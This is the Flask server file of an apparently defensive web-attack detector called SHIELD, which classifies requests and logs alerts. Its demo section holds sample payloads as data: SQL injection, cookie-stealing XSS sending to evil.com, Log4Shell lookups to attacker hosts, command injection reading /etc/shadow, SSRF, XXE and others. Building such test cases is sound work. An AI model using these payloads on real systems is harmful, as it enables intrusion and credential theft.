"""SHIELD — Flask API Server"""

import os
from datetime import datetime
from flask import Flask, request, jsonify, send_file, send_from_directory
from flask_cors import CORS

from detector   import run_rules
from classifier import classify
from logger     import (save_alert, get_alerts, update_alert, get_stats,
                        get_audit_log, log_traffic, get_traffic,
                        get_blocked_ips, unblock_ip, is_blocked)
from geo        import get_location
from report     import generate_report

app = Flask(__name__, static_folder="../frontend")
CORS(app)

FRONTEND_DIR = os.path.join(os.path.dirname(__file__), "..", "frontend")
REPORTS_DIR  = os.path.join(os.path.dirname(__file__), "..", "reports")

@app.route("/")
def index():
    return send_from_directory(FRONTEND_DIR, "index.html")

@app.route("/<path:path>")
def static_files(path):
    return send_from_directory(FRONTEND_DIR, path)

# ── Analyze ───────────────────────────────────────────────────────────────────

@app.route("/api/analyze", methods=["POST"])
def analyze():
    data    = request.get_json(force=True)
    method  = data.get("method",  "GET")
    url     = data.get("url",     "/")
    body    = data.get("body",    "")
    headers = data.get("headers", "")
    src_ip  = data.get("src_ip",  request.remote_addr or "unknown")

    # Get geo for this IP
    geo = get_location(src_ip)

    # Check if IP is already blocked
    already_blocked = is_blocked(src_ip)

    rule_result = run_rules(method, url, body, headers)

    if rule_result or already_blocked:
        try:
            ml_result  = classify(method, url, body, headers)
            confidence = ml_result["confidence"]
        except Exception:
            confidence = 0.0

        attack_type = rule_result["attack_type"] if rule_result else "blocked_ip"
        severity    = rule_result["severity"]    if rule_result else "HIGH"

        alert = {
            "src_ip":          src_ip,
            "method":          method,
            "url":             url,
            "attack_type":     attack_type,
            "severity":        severity,
            "confidence":      confidence,
            "description":     rule_result["description"] if rule_result else "Request from blocked IP address.",
            "recommendation":  rule_result["recommendation"] if rule_result else "IP is on blocklist. Monitor and investigate.",
            "detection_method": "hybrid",
            "geo":             geo,
        }
        alert_id = save_alert(alert)
        log_traffic(method, url, src_ip, flagged=True, attack_type=attack_type, geo=geo)
        return jsonify({"flagged": True, "alert_id": alert_id, **alert})

    log_traffic(method, url, src_ip, flagged=False, geo=geo)
    return jsonify({"flagged": False, "message": "Request appears clean."})


@app.route("/api/analyze/batch", methods=["POST"])
def analyze_batch():
    data    = request.get_json(force=True)
    reqs    = data.get("requests", [])
    results = []
    for req in reqs:
        method  = req.get("method",  "GET")
        url     = req.get("url",     "/")
        body    = req.get("body",    "")
        headers = req.get("headers", "")
        src_ip  = req.get("src_ip",  "unknown")
        geo     = get_location(src_ip)
        rule_result = run_rules(method, url, body, headers)
        if rule_result:
            try:
                confidence = classify(method, url, body, headers)["confidence"]
            except Exception:
                confidence = 0.0
            alert = {
                "src_ip": src_ip, "method": method, "url": url,
                "attack_type": rule_result["attack_type"],
                "severity": rule_result["severity"],
                "confidence": confidence,
                "description": rule_result["description"],
                "recommendation": rule_result["recommendation"],
                "detection_method": "hybrid", "geo": geo,
            }
            alert_id = save_alert(alert)
            log_traffic(method, url, src_ip, flagged=True,
                        attack_type=rule_result["attack_type"], geo=geo)
            results.append({"flagged": True, "alert_id": alert_id, **alert})
        else:
            log_traffic(method, url, src_ip, flagged=False, geo=geo)
            results.append({"flagged": False, "url": url})
    return jsonify({"results": results, "total": len(results),
                    "flagged": sum(1 for r in results if r["flagged"])})

# ── Traffic & Alerts ──────────────────────────────────────────────────────────

@app.route("/api/traffic", methods=["GET"])
def traffic():
    return jsonify(get_traffic(
        limit=int(request.args.get("limit", 200)),
        attack_type=request.args.get("attack_type"),
        date_from=request.args.get("date_from"),
        date_to=request.args.get("date_to"),
    ))

@app.route("/api/alerts", methods=["GET"])
def alerts():
    return jsonify(get_alerts(
        limit=int(request.args.get("limit", 100)),
        attack_type=request.args.get("attack_type"),
        severity=request.args.get("severity"),
        status=request.args.get("status"),
        date_from=request.args.get("date_from"),
    ))

@app.route("/api/alerts/<int:alert_id>", methods=["PATCH"])
def patch_alert(alert_id):
    data   = request.get_json(force=True)
    status = data.get("status", "Pending")
    note   = data.get("note", "")
    update_alert(alert_id, status, note)
    return jsonify({"success": True})

@app.route("/api/stats", methods=["GET"])
def stats():
    return jsonify(get_stats())

@app.route("/api/audit", methods=["GET"])
def audit():
    return jsonify(get_audit_log())

# ── Blocked IPs ───────────────────────────────────────────────────────────────

@app.route("/api/blocked", methods=["GET"])
def blocked():
    return jsonify(get_blocked_ips())

@app.route("/api/blocked/<ip>/unblock", methods=["POST"])
def unblock(ip):
    unblock_ip(ip)
    return jsonify({"success": True})

# ── Report ────────────────────────────────────────────────────────────────────

@app.route("/api/report", methods=["GET"])
def report():
    alerts_data = get_alerts(200)
    stats_data  = get_stats()
    ts          = datetime.now().strftime("%Y%m%d_%H%M%S")
    out_path    = os.path.join(REPORTS_DIR, f"shield_report_{ts}.pdf")
    os.makedirs(REPORTS_DIR, exist_ok=True)
    generate_report(alerts_data, stats_data, out_path)
    return send_file(out_path, as_attachment=True,
                     download_name=f"SHIELD_Incident_Report_{ts}.pdf")

# ── Demo ──────────────────────────────────────────────────────────────────────

DEMO_ATTACKS = {
    "sqli":            {"method":"GET",  "url":"/api/user?id=1' UNION SELECT username,password FROM users--","body":"","headers":"Host: demo.deal.drdo","src_ip":"203.0.113.42"},
    "xss":             {"method":"POST", "url":"/api/comment","body":"text=<script>document.location='http://evil.com/?c='+document.cookie</script>","headers":"Content-Type: application/x-www-form-urlencoded","src_ip":"185.220.101.34"},
    "path_traversal":  {"method":"GET",  "url":"/download?file=../../../etc/passwd","body":"","headers":"Host: demo.deal.drdo","src_ip":"45.33.32.156"},
    "cmd_injection":   {"method":"POST", "url":"/api/ping","body":"host=127.0.0.1;cat /etc/shadow","headers":"Content-Type: application/json","src_ip":"91.108.4.1"},
    "ssrf":            {"method":"GET",  "url":"/fetch?url=http://169.254.169.254/latest/meta-data/","body":"","headers":"Host: demo.deal.drdo","src_ip":"198.51.100.22"},
    "log4shell":       {"method":"GET",  "url":"/api/search?q=${jndi:ldap://evil.com/exploit}","body":"","headers":"User-Agent: ${jndi:ldap://attacker.com/a}","src_ip":"103.21.244.0"},
    "jwt_tampering":   {"method":"GET",  "url":"/api/admin/users","body":"","headers":"Authorization: Bearer eyJhbGciOiJub25lIn0.eyJ1c2VyIjoiYWRtaW4ifQ.","src_ip":"223.71.167.163"},
    "sensitive_files": {"method":"GET",  "url":"/.env","body":"","headers":"Host: demo.deal.drdo","src_ip":"61.177.172.55"},
    "xxe":             {"method":"POST", "url":"/api/xml","body":'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',"headers":"Content-Type: application/xml","src_ip":"194.165.16.77"},
    "open_redirect":   {"method":"GET",  "url":"/login?next=https://evil.com/phishing","body":"","headers":"Host: demo.deal.drdo","src_ip":"185.107.80.202"},
    "nosql_injection": {"method":"POST", "url":"/api/login","body":'{"username":{"$gt":""},"password":{"$gt":""}}',"headers":"Content-Type: application/json","src_ip":"89.248.167.131"},
}

@app.route("/api/demo/<attack_type>", methods=["POST"])
def demo(attack_type):
    if attack_type not in DEMO_ATTACKS:
        return jsonify({"error": "Unknown demo type"}), 400
    req         = DEMO_ATTACKS[attack_type]
    rule_result = run_rules(req["method"], req["url"], req["body"], req["headers"])
    geo         = get_location(req["src_ip"])
    if rule_result:
        try:
            confidence = classify(req["method"], req["url"], req["body"], req["headers"])["confidence"]
        except Exception:
            confidence = 85.0
        alert = {
            "src_ip":          req["src_ip"],
            "method":          req["method"],
            "url":             req["url"],
            "attack_type":     rule_result["attack_type"],
            "severity":        rule_result["severity"],
            "confidence":      confidence,
            "description":     rule_result["description"],
            "recommendation":  rule_result["recommendation"],
            "detection_method": "hybrid (demo)",
            "geo":             geo,
        }
        alert_id = save_alert(alert)
        log_traffic(req["method"], req["url"], req["src_ip"],
                    flagged=True, attack_type=rule_result["attack_type"], geo=geo)
        return jsonify({"flagged": True, "alert_id": alert_id, **alert})
    return jsonify({"flagged": False})

if __name__ == "__main__":
    print("\n🛡️  SHIELD is running → http://localhost:5000\n")
    app.run(debug=True, port=5000)
